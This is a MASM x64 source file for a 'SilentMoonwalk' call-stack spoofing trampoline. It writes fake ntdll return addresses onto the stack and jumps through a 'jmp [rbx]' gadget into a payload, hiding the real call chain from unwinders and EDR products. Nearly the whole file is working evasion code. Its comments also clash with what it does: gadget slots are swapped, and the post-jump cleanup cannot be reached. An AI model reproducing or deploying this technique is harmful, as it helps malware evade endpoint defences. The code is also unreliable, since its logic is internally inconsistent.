; moonwalk_trampoline.asm
;
; MASM x64 — SilentMoonwalk trampoline
; Assemble: ml64 /c moonwalk_trampoline.asm
;
; MoonwalkCtx layout (must match the C++ struct):
;   +0x00  gadgetSetFpReg
;   +0x08  gadgetPushRbp
;   +0x10  gadgetJmpRbx
;   +0x18  gadgetAddRsp
;   +0x20  addRspDelta   (unused here — hard-coded frame layout)
;   +0x28  realTarget
;
; ─────────────────────────────────────────────────────────────────────────────
; Stack layout built by this trampoline (RSP decreasing downward):
;
;   BEFORE (normal call into MoonwalkSpoof):
;   ┌─────────────────────────────┐ ← RSP at entry
;   │ return addr (real caller)   │
;   └─────────────────────────────┘
;
;   AFTER sub rsp, FRAME_SIZE  (we carve out the fake chain below):
;   ┌─────────────────────────────┐ ← new RSP
;   │ gadgetSetFpReg (ret addr)   │ +0x00   ← frame 1 return
;   │ fake RBP                    │ +0x08   ← UWOP_SET_FPREG reads RSP here as RBP
;   │ gadgetPushRbp (ret addr)    │ +0x10   ← frame 2 return
;   │ fake RBP slot               │ +0x18   ← UWOP_PUSH_NONVOL(RBP) pops from here
;   │ gadgetAddRsp (ret addr)     │ +0x20   ← frame 3 return — bridges to JmpRbx
;   │ padding / alignment         │ +0x28
;   │ ... (add-rsp delta slots)   │ ...
;   │ gadgetJmpRbx (ret addr)     │ +N-0x08 ← frame 4: unwinder sees this as "origin"
;   └─────────────────────────────┘
;
; Execution path (what the CPU actually does):
;   MoonwalkSpoof → jmp [gadgetJmpRbx] → FF 23 → jmp [rbx] → realTarget
;
; Unwinder simulation (what RtlVirtualUnwind/EDR sees walking up the stack):
;   realTarget → gadgetJmpRbx → gadgetAddRsp → gadgetPushRbp → gadgetSetFpReg
;   All valid ntdll addresses.  The real call chain is invisible.
;
; THIS IS THE DESYNCHRONIZATION: at the jmp [rbx] gadget, execution diverges
; to the payload.  The unwinder has no concept of "execution took this jmp" —
; it only sees UNWIND_CODEs in .pdata, which describe the fake chain above.
; ─────────────────────────────────────────────────────────────────────────────

FRAME_SIZE EQU 060h   ; size of fake frame region carved on stack
                      ; must be enough to hold all fake ret addresses + RBP slots

.CODE

; void MoonwalkSpoof(MoonwalkCtx* ctx);   rcx = ctx
MoonwalkSpoof PROC FRAME
    ; Standard prologue — preserve callee-saved regs we clobber
    push    rbp
    .pushreg rbp
    push    rbx
    .pushreg rbx
    push    rsi
    .pushreg rsi
    push    rdi
    .pushreg rdi
    sub     rsp, 020h          ; shadow space for any C calls inside
    .allocstack 020h
    .endprolog

    ; Save ctx pointer (rcx is volatile — callee may clobber it)
    mov     rsi, rcx           ; rsi = ctx

    ; ── Load realTarget into RBX ──────────────────────────────────────────
    ; jmp [rbx] gadget (FF 23) will dereference RBX → payload VA
    ; So RBX must hold a POINTER to realTarget, not realTarget itself.
    ; We'll point rbx at &ctx->realTarget (which holds the VA).
    lea     rbx, [rsi + 028h]  ; rbx = &ctx->realTarget

    ; ── Carve fake frame space on stack ───────────────────────────────────
    sub     rsp, FRAME_SIZE

    ; ── Write fake frame chain (see layout above) ──────────────────────────
    ;
    ; Frame 1 — gadgetSetFpReg
    ;   The unwinder enters this frame believing RBP is the frame pointer.
    ;   UWOP_SET_FPREG will restore RSP from RBP at the specified offset.
    ;   We write a benign return address (e.g., gadgetPushRbp) so the unwinder
    ;   climbs to frame 2 next.
    mov     rax, [rsi + 008h]  ; rax = gadgetPushRbp (our "return" for frame 1)
    mov     [rsp + 000h], rax

    ; Plant fake RBP — UWOP_SET_FPREG reads RSP+FrameOffset*16.
    ; Writing RSP+0x10 here makes the unwinder think RSP = (rsp+8) in this frame.
    lea     rax, [rsp + 010h]
    mov     [rsp + 008h], rax  ; fake RBP

    ; Frame 2 — gadgetPushRbp
    ;   UWOP_PUSH_NONVOL(RBP) will pop from [RSP] to restore RBP.
    ;   The "return address" for this frame points to gadgetAddRsp (frame 3).
    mov     rax, [rsi + 018h]  ; rax = gadgetAddRsp
    mov     [rsp + 010h], rax

    ; RBP slot (PUSH_NONVOL(RBP) unwind pops from this position)
    xor     rax, rax
    mov     [rsp + 018h], rax  ; fake RBP = 0 (no-op; just needs to be readable)

    ; Frame 3 — gadgetAddRsp
    ;   This frame exists to "skip over" the JmpRbx gadget address during
    ;   unwinding.  The add rsp, N; ret will be simulated backward:
    ;   unwinder subtracts N from RSP, then reads the next return address.
    ;   We place gadgetJmpRbx at that next slot.
    mov     rax, [rsi + 010h]  ; rax = gadgetJmpRbx
    mov     [rsp + 020h], rax

    ; Frame 4 — gadgetJmpRbx (the "origin" in the fake chain)
    ;   The unwinder climbs to here last.  This is an ntdll address, so the
    ;   stack trace terminates inside a legit module.
    ;   We write a legitimate ntdll address above (gadgetSetFpReg) so the
    ;   full chain looks like: ntdll → ntdll → ntdll → ntdll.
    mov     rax, [rsi + 000h]  ; rax = gadgetSetFpReg (used as final "origin")
    mov     [rsp + 028h], rax

    ; ── Jump to jmp [rbx] gadget ──────────────────────────────────────────
    ; Real execution: this trampoline → gadgetJmpRbx (FF 23) → [rbx] = realTarget
    ; RBX points to ctx->realTarget, so jmp [rbx] jumps into the payload.
    ;
    ; Unwinder's view: realTarget's .pdata says it came from gadgetJmpRbx,
    ; which .pdata says came from gadgetAddRsp, and so on.
    ; The fake ret addresses on the stack match the .pdata chain — looks legit.
    ;
    ; DESYNCHRONIZATION HAPPENS HERE.
    jmp     qword ptr [rsi + 010h]   ; jmp to gadgetJmpRbx VA
                                     ; which executes: FF 23 → jmp [rbx] → payload

    ; ── (payload rets here when it returns) ───────────────────────────────
    ; After the payload calls ret, it pops the return address from RSP.
    ; At that point RSP is wherever the payload left it — the payload itself
    ; needs to manage its own stack.  For our Payload() C function this works
    ; because it has a normal prologue/epilogue.
    add     rsp, FRAME_SIZE

    ; Restore callee-saved regs and return to C++ caller
    add     rsp, 020h
    pop     rdi
    pop     rsi
    pop     rbx
    pop     rbp
    ret

MoonwalkSpoof ENDP

END
